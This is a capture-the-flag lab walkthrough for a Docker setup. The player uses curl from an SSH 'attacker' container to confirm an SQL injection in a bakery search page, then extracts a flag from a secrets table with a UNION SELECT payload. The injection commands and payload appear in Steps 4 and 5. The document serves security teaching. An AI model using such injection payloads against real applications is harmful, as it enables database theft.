# WALKTHROUGH: every command is run from inside the attacker SSH shell

> Replace each "Output" block with YOUR real terminal output after testing.

## Step 0: Start the lab (on the host)

```bash
cp .env.example .env && docker compose up -d --build
docker compose ps
```

## Step 1: Connect via SSH

```bash
ssh -p 2222 c213_operator@127.0.0.1
```

You are now inside the `attacker` container.

## Step 2: Prove network isolation

The database is on `internal-net` only, so it must be unreachable:

```bash
ping -c 1 db
```
ping: bad address 'db'

The proxy is reachable through Docker DNS:

```bash
curl -i http://proxy
```
`HTTP/1.1 200 OK`

## Step 3: Explore the application

```bash
curl "http://proxy/search?q=baguette"
```
#2 - Baguette: Crusty French baguette

## Step 4: Confirm the injection

```bash
curl -G "http://proxy/search" --data-urlencode "q='"
```
SQL error: unterminated quoted string...

## Step 5: Extract the flag with UNION

The query returns 3 columns (`id`, `name`, `description`), so our UNION needs 3 columns too:

```bash
curl -G "http://proxy/search" \
  --data-urlencode "q=' UNION SELECT id,flag,'x' FROM secrets--"
```

Expected output contains:

```
CODE213{bakery_flag_sqli_2026}
```

## Why it works

1. `curl` sends the payload to `proxy` (the single entry point on both networks).
2. `proxy` forwards it over `internal-net` to `web-app`.
3. `web-app` concatenates the payload into the SQL, so `db` executes `... UNION SELECT id,flag,'x' FROM secrets`.
4. The flag row comes back through `web-app` and `proxy` to the player's SSH terminal.
